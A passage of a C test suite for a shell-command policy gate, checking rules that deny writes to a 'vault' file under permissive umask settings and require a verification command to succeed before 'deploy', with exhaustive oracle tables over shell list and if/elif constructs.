  check_with_limits(gate, "umask 077; umask 000 >vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >>vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; emit row >vault >elsewhere", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; inspect row <vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >elsewhere 2>&1", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row 2>&1 >vault", &open_limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4792);

  check_with_limits(gate, "umask 000; emit row >\"$name\"", &open_limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; (emit row >vault)", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; (emit row >vault)", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; true || emit row >vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 077; command -- true >vault 2>&1",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; command -- true >vault 2>&1",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; >vault", &open_limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; >./vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 077; MODE=changed >vault", &open_limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4792);

  check_with_limits(gate, "umask 000; { umask 077; emit row; } >vault",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; { umask 000; emit row; } >vault",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check_with_limits(gate, "umask 000; [[ -z x ]] >vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; ! [[ -n x ]] >vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT) == SG_OK);

  check_with_limits(gate, "umask go=; emit row >vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask go=r; emit row >vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask g=o; emit row >vault", &open_limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4792);

  st_policy_t *emitter = command_policy("emit *");
  sg_effect_rule_t together[] = {
      rule,
      {.id = 4793,
       .first = {.kind = SG_EFFECT_COMMAND_UMASK,
                 .required_umask = 0077,
                 .owner_policy = emitter},
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE},
  };
  CHECK(sg_gate_set_effect_rules(gate, together, 2) == SG_OK);
  check_with_limits(gate, "umask 000; umask 077 >vault; emit row", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; umask 000 >vault && emit row",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4793);
  check_with_limits(gate, "umask 077; emit row >vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; umask go= >vault >later || emit row",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask go=; umask go+r >vault && emit row",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4793);
  sg_effect_rule_t selected = rule;
  selected.first.owner_policy = emitter;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(gate, "umask 000; inspect row >vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; { emit row; } >vault", &open_limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4792);

  sg_effect_rule_t invalid = selected;
  invalid.first.path = "vault";
  invalid.first.path_length = 5;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = selected;
  invalid.first.required_umask = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid.first.required_umask = 01000;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = selected;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "umask 000; emit row >vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);

  sg_effect_rule_t many[160];
  for (size_t j = 0; j < sizeof many / sizeof *many; ++j) {
    many[j] = rule;
    many[j].id = 8400 + j;
    many[j].first.required_umask = (j & 077u) | 1u;
  }
  CHECK(sg_gate_set_effect_rules(gate, many, 160) == SG_OK);
  const char mixed[] =
      "umask 000; emit row >./secondary; umask 077; emit row >./vault";
  check_with_limits(gate, mixed, &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  many[159].first.path = "/project/secondary";
  many[159].first.path_length = sizeof("/project/secondary") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, many, 160) == SG_OK);
  check_with_limits(gate, mixed, &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY,
                    8559);

  /* A legacy retained graph can have only the byte relation. It must not
   * turn missing setup evidence into permission or a definite violation. */
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char legacy[] = "umask 000; emit row >vault";
  CHECK(shell_dep_graph_parse(legacy, sizeof legacy - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t uncertain;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &uncertain) ==
        SG_OK);
  CHECK(uncertain.status == SG_EFFECT_UNKNOWN && uncertain.rule_id == 4792);

  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check_with_limits(gate, "umask 077; [[ a == a ]] | true >vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; [[ a == a ]] | true >vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] >vault | [[ b == b ]]",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; [[ a == a ]] >vault | [[ b == b ]]",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate,
                    "umask 022; [[ a == a ]] | [[ b == b ]] >vault >elsewhere",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | >vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; [[ a == a ]] | >vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 022; >vault >elsewhere | [[ b == b ]]",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | true note >vault",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "umask 022; true note >vault >elsewhere | [[ a == a ]]",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | &>>vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; &>vault >elsewhere | [[ a == a ]]",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  CHECK(sg_gate_set_reject_mask(
            gate, SG_REJECT_MASK_DEFAULT &
                      ~(SHELL_FEAT_CONDITIONALS | SHELL_FEAT_ARITH)) == SG_OK);
  check_with_limits(gate, "umask 077; [[ a == a ]] | (( 1 )) &>vault",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; [[ a == a ]] &>>vault | (( 1 ))",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | 1<>vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; 1<>vault >elsewhere | [[ a == a ]]",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | true note 0>vault",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "umask 022; true note 0>vault 0<elsewhere | [[ a == a ]]",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; { true note; } 0>vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; { true note; } 0>>vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | true note >vault 2>&1",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "umask 022; true note >vault 2>&1 >elsewhere | [[ a == a ]]",
      &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | true note 2<>vault 0<&2",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; [[ a == a ]] | true note 2<>vault 0<&2",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | true note >vault 1>&-",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; [[ a == a ]] | true note >vault 1>&-",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; [[ a == a ]] | true note >vault 2>&1-",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 022; [[ a == a ]] | true note >vault 2>&1-",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; emit row >vault 2>&1", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row >vault 2>&1", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; emit row >vault 2>&1- 2>&-", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; emit row >vault 2>&1- 2>&-", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; ! [[ -n x ]] >vault 2>&1", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~(SHELL_FEAT_HERESTRING |
                                            SHELL_FEAT_HEREDOC |
                                            SHELL_FEAT_CONDITIONALS)) == SG_OK);
  check_with_limits(gate, "umask 000; { emit row; } <<<vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; { emit row; } <<'EOF'\nvault\nEOF\n",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row <<<data >vault", &open_limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; { umask 000; emit row; } >vault <<<data",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; { umask 077; emit row; } <<<data >vault",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; emit row 9<<<vault <<<data", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "umask 077; { umask 000; emit row; } 9<<<aux <<<data >vault",
      &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "umask 000; { umask 077; emit row; } >vault 9<<<aux <<<data",
      &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 000; emit row 8<<<data 0<&8-", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row 8<<<data 0<&8- >vault",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; emit row >vault 8<<<data 0<&8",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; { emit row; } 8<<<data 0<&8-",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "umask 000; { umask 077; emit row; } 8<<<data 0<&8- >vault",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate,
                    "umask 077; { umask 000; emit row; } >vault 8<<<data 0<&8",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row 8<<<data 0<&8- 9<<<vault",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "umask 000; { umask 077; emit row; } 8<<<data 0<&8- 9<<<aux >vault",
      &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(
      gate, "umask 077; { umask 000; emit row; } >vault 8<<<data 0<&8 9<<<aux",
      &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row 8<<<data 0<&8- 8<<<vault",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "umask 000; { umask 077; emit row; } 8<<<data 0<&8- 8>vault",
      &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(
      gate, "umask 077; { umask 000; emit row; } 8<<<data 0<&8- 8>vault",
      &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row <<<vault", &open_limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; emit row <<'EOF'\nvault\nEOF\n",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; { umask 077; emit row; } 9>vault 8>&9-",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; { umask 000; emit row; } 9>vault 8>&9-",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask 000; { umask 077; emit row; } >vault 2>&1-",
                    &open_limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4792);
  check_with_limits(gate, "umask 077; { umask 000; emit row; } >vault 2>&1-",
                    &open_limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(emitter);
  st_policy_free(commands);
}

static void test_prior_success_pair_reuse(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("verify");
  add_command_pattern(commands, "inspect");
  add_command_pattern(commands, "deploy");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *verify = command_policy("verify");
  st_policy_t *deploy = command_policy("deploy");
  st_policy_t *inspect = command_policy("inspect");
  sg_effect_rule_t rules[4] = {{
      .id = 210,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = deploy},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
  }};
  rules[1] = rules[0];
  rules[1].id = 211;
  rules[2] = rules[0];
  rules[2].id = 212;
  rules[3] = rules[0];
  rules[3].id = 213;

  CHECK(sg_gate_set_effect_rules(gate, rules, 4) == SG_OK);
  check(gate, "verify && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check(gate, "verify; deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 210);
  CHECK(graph.nodes[hit.first_owner].cmd.token_lens[0] == 6);
  CHECK(!memcmp(graph.nodes[hit.first_owner].cmd.tokens[0], "deploy", 6));
  check(gate, "verify | inspect; deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        210); /* Reuses the bounded fallback result, not a proof. */
  check(gate, "verify && deploy", SG_EFFECT_NO_MATCH, 0, 0);

  /* Same verifier, different target must consult the reusable trace. */
  rules[2].first.owner_policy = inspect;
  rules[3].first.owner_policy = inspect;
  CHECK(sg_gate_set_effect_rules(gate, rules, 4) == SG_OK);
  hit = check(gate, "inspect; verify && deploy", SG_EFFECT_UNKNOWN,
              SG_VERDICT_DENY, 212);
  CHECK(graph.nodes[hit.first_owner].cmd.token_lens[0] == 7);
  CHECK(!memcmp(graph.nodes[hit.first_owner].cmd.tokens[0], "inspect", 7));

  /* Same target, different verifier must replace the cut set. */
  rules[2].first.owner_policy = deploy;
  rules[2].second.owner_policy = inspect;
  rules[3].first.owner_policy = deploy;
  rules[3].second.owner_policy = inspect;
  CHECK(sg_gate_set_effect_rules(gate, rules, 4) == SG_OK);
  check(gate, "verify && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 212);
  /* First target pauses at the first invocation. Subsequent targets use
   * the prefix, resume past it, and can alternate verifier cut frontiers. */
  rules[0].first.owner_policy = inspect;
  rules[1].first.owner_policy = deploy;
  rules[2].first.owner_policy = deploy;
  rules[3].first.owner_policy = inspect;
  rules[1].second.owner_policy = inspect;
  rules[2].second.owner_policy = verify;
  rules[3].second.owner_policy = inspect;
  CHECK(sg_gate_set_effect_rules(gate, rules, 4) == SG_OK);
  const char resumed[] = "inspect; verify; deploy";
  CHECK(shell_dep_graph_parse(resumed, sizeof(resumed) - 1, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  st_policy_stats_t before, after;
  st_policy_get_stats(deploy, &before);
  sg_effect_result_t continued;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &continued) ==
        SG_OK);
  st_policy_get_stats(deploy, &after);
  CHECK(after.eval_count > before.eval_count);
  CHECK(continued.status == SG_EFFECT_UNKNOWN && continued.rule_id == 210);
  CHECK(
      !memcmp(graph.nodes[continued.first_owner].cmd.tokens[0], "inspect", 7));

  sg_gate_free(gate);
  st_policy_free(inspect);
  st_policy_free(deploy);
  st_policy_free(verify);
  st_policy_free(commands);
}

/* A concrete status table for the bounded abstract model, independent of
 * the compiled evaluator's propagation of unguarded list statuses. */
static bool oracle_unguarded(const unsigned connector[3], unsigned guards,
                             unsigned inverted) {
  for (unsigned outcomes = 0; outcomes < 8; ++outcomes) {
    bool verified = false, succeeded = (outcomes & 1u) != 0;
    verified |= succeeded && (guards & 1u);
    succeeded ^= (inverted & 1u) != 0;
    for (unsigned i = 0; i < 3; ++i) {
      bool runs = connector[i] == 0 || (connector[i] == 1) == succeeded;
      if (i == 2) {
        if (runs && !verified)
          return true;
      } else if (runs) {
        unsigned bit = 2u << i;
        succeeded = (outcomes & bit) != 0;
        verified |= succeeded && (guards & bit);
        succeeded ^= (inverted & bit) != 0;
      }
    }
  }
  return false;
}

static void test_prior_success_status_table(sg_gate_t *gate) {
  static const char *names[] = {"stage_a", "stage_b", "stage_c"};
  static const char *operators[] = {";", "&&", "||"};
  st_policy_t *target = command_policy("deploy");
  for (unsigned guards = 0; guards < 8; ++guards) {
    st_policy_t *verify = command_policy("irrelevant");
    for (unsigned i = 0; i < 3; ++i)
      if (guards & (1u << i))
        add_command_pattern(verify, names[i]);
    sg_effect_rule_t rule = {
        .id = 122,
        .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = target},
        .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
        .outcome = SG_VERDICT_DENY,
        .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
    };
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (unsigned op = 0; op < 27; ++op) {
      unsigned c[3] = {op % 3, (op / 3) % 3, op / 9};
      for (unsigned invert = 0; invert < 8; ++invert) {
        char source[80];
        int len =
            snprintf(source, sizeof source, "%s%s %s %s%s %s %s%s %s deploy",
                     invert & 1u ? "! " : "", names[0], operators[c[0]],
                     invert & 2u ? "! " : "", names[1], operators[c[1]],
                     invert & 4u ? "! " : "", names[2], operators[c[2]]);
        CHECK(len > 0 && (size_t)len < sizeof source);
        CHECK(shell_dep_graph_parse(source, (size_t)len, "/project", NULL,
                                    &graph) == SHELL_DEP_OK);
        sg_effect_result_t effect;
        CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &effect) ==
              SG_OK);
        bool unguarded = oracle_unguarded(c, guards, invert);
        CHECK(effect.status ==
              (unguarded ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH));
        if (unguarded)
          CHECK(effect.verdict == SG_VERDICT_DENY && effect.rule_id == 122);
      }
    }
    for (unsigned has_else = 0; has_else < 2; ++has_else)
      for (unsigned op = 0; op < 3; ++op)
        for (unsigned mask = 0; mask < (has_else ? 16u : 8u); ++mask) {
          char source[120];
          unsigned invert = has_else ? mask : (mask & 3u) | ((mask & 4u) << 1);
          const char *prefix = invert & 8u ? "! " : "";
          const char *condition_prefix = invert & 1u ? "! " : "";
          const char *then_prefix = invert & 2u ? "! " : "";
          int len =
              has_else
                  ? snprintf(source, sizeof source,
                             "%sif %sstage_a; then %sstage_b; else "
                             "%sstage_c; fi %s deploy",
                             prefix, condition_prefix, then_prefix,
                             invert & 4u ? "! " : "", operators[op])
                  : snprintf(source, sizeof source,
                             "%sif %sstage_a; then %sstage_b; fi %s deploy",
                             prefix, condition_prefix, then_prefix,
                             operators[op]);
          CHECK(len > 0 && (size_t)len < sizeof source);
          CHECK(shell_dep_graph_parse(source, (size_t)len, "/project", NULL,
                                      &graph) == SHELL_DEP_OK);
          bool unguarded = false;
          for (unsigned outputs = 0; outputs < 8; ++outputs) {
            bool condition = (outputs & 1u) != 0;
            unsigned chosen = (condition ^ ((invert & 1u) != 0)) ? 2u
                              : has_else                         ? 4u
                                                                 : 0u;
            bool success = (outputs & chosen) != 0;
            bool checked =
                (condition && (guards & 1u)) || (success && (guards & chosen));
            bool returned = (!chosen || (success ^ ((invert & chosen) != 0))) ^
                            ((invert & 8u) != 0);
            bool runs = op == 0 || (op == 1) == returned;
            unguarded |= runs && !checked;
          }
          sg_effect_result_t effect;
          CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &effect) ==
                SG_OK);
          CHECK(effect.status ==
                (unguarded ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH));
          if (unguarded)
            CHECK(effect.verdict == SG_VERDICT_DENY && effect.rule_id == 122);
        }
    CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
    st_policy_free(verify);
  }
  st_policy_free(target);
}

static bool oracle_runs(unsigned connector, bool success) {
  return connector == 0 || (connector == 1) == success;
}

/* Enumerate concrete command outcomes independently of the unguarded-status
 * transfer, including command skips inside each selected section. */
static SHELL_NONNULL(1) bool oracle_if_lists(const unsigned op[3],
                                             unsigned guards) {
  for (unsigned outcomes = 0; outcomes < 32; ++outcomes) {
    bool status = (outcomes & 1u) != 0;
    bool verified = status && (guards & 1u);
    if (oracle_runs(op[0], status)) {
      status = (outcomes & 2u) != 0;
      verified |= status && (guards & 2u);
    }
    if (status) {
      status = (outcomes & 4u) != 0;
      verified |= status && (guards & 4u);
      if (oracle_runs(op[1], status)) {
        status = (outcomes & 8u) != 0;
        verified |= status && (guards & 8u);
      }
    } else {
      status = (outcomes & 16u) != 0;
      verified |= status && (guards & 16u);
    }
    if (oracle_runs(op[2], status) && !verified)
      return true;
  }
  return false;
}

static void test_prior_success_if_list_table(sg_gate_t *gate) {
  static const char *names[] = {"stage_a", "stage_b", "stage_c", "stage_d",
                                "stage_e"};
  static const char *operators[] = {";", "&&", "||"};
  static const unsigned masks[] = {2, 4, 20, 30};
  st_policy_t *target = command_policy("deploy");
  for (size_t g = 0; g < sizeof masks / sizeof masks[0]; ++g) {
    st_policy_t *verify = command_policy("irrelevant");
    for (unsigned i = 0; i < 5; ++i)
      if (masks[g] & (1u << i))
        add_command_pattern(verify, names[i]);
    sg_effect_rule_t rule = {
        .id = 123,
        .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = target},
        .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
        .outcome = SG_VERDICT_DENY,
        .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
    };
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (unsigned k = 0; k < 27; ++k) {
      unsigned op[3] = {k % 3, (k / 3) % 3, k / 9};
      char source[128];
      int len = snprintf(source, sizeof source,
                         "if stage_a %s stage_b; then stage_c %s stage_d; "
                         "else stage_e; fi %s deploy",
                         operators[op[0]], operators[op[1]], operators[op[2]]);
      CHECK(len > 0 && (size_t)len < sizeof source);
      CHECK(shell_dep_graph_parse(source, (size_t)len, "/project", NULL,
                                  &graph) == SHELL_DEP_OK);
      sg_effect_result_t effect;
      CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &effect) ==
            SG_OK);
      bool unguarded = oracle_if_lists(op, masks[g]);
      CHECK(effect.status ==
            (unguarded ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH));
      if (unguarded)
        CHECK(effect.verdict == SG_VERDICT_DENY && effect.rule_id == 123);
    }
    CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
    st_policy_free(verify);
  }
  st_policy_free(target);
}

static bool oracle_elif(unsigned connector, unsigned guards, bool has_else,
                        bool redirected, bool inverted) {
  /* No verifier can have run on the compound setup failure route. */
  if (redirected && oracle_runs(connector, false))
    return true;
  for (unsigned outcomes = 0; outcomes < 32; ++outcomes) {
    unsigned reached = 1u;
    unsigned selected = 0;
    if (outcomes & 1u)
      selected = 2u;
    else {
      reached |= 4u;
      if (outcomes & 4u)
        selected = 8u;
      else if (has_else)
        selected = 16u;
    }
    bool status = (!selected || (outcomes & selected) != 0) != inverted;
    bool verified = (outcomes & guards & (reached | selected)) != 0;
    if (oracle_runs(connector, status) && !verified)
      return true;
  }
  return false;
}

static void test_prior_success_elif_table(sg_gate_t *gate) {
  static const char *names[] = {"stage_a", "stage_b", "stage_c", "stage_d",
                                "stage_e"};
  static const char *operators[] = {";", "&&", "||"};
  static const unsigned masks[] = {0, 26, 10, 5};
  st_policy_t *target = command_policy("deploy");
  for (size_t g = 0; g < sizeof masks / sizeof masks[0]; ++g) {
    st_policy_t *verify = command_policy("irrelevant");
    for (unsigned i = 0; i < 5; ++i)
      if (masks[g] & (1u << i))
        add_command_pattern(verify, names[i]);
    sg_effect_rule_t rule = {
        .id = 124,
        .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = target},
        .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
        .outcome = SG_VERDICT_DENY,
        .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
    };
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (unsigned has_else = 0; has_else < 2; ++has_else)
      for (unsigned op = 0; op < 3; ++op)
        for (unsigned form = 0; form < 6; ++form) {
          unsigned redir = form / 2u;
          bool inverted = (form & 1u) != 0;
          static const char *redirects[] = {"", " >log <config",
                                            " <config >log"};
          char source[128];
          int len = snprintf(
              source, sizeof source,
              "%sif stage_a; then stage_b; elif stage_c; then stage_d; "
              "%sfi%s %s deploy",
              inverted ? "! " : "", has_else ? "else stage_e; " : "",
              redirects[redir], operators[op]);
          CHECK(len > 0 && (size_t)len < sizeof source);
          CHECK(shell_dep_graph_parse(source, (size_t)len, "/project", NULL,
                                      &graph) == SHELL_DEP_OK);
          if (!g) {
            shell_flow_graph_t flow;
            CHECK(shell_dep_graph_validate(&graph).valid);
            if (!shell_flow_graph_build(&graph, &flow)) {
              fprintf(stderr, "Expected conditional CFG: %s\n", source);
              exit(EXIT_FAILURE);
            }
          }
          sg_effect_result_t effect;
          CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &effect) ==
                SG_OK);
          bool unguarded =
              oracle_elif(op, masks[g], has_else != 0, redir != 0, inverted);
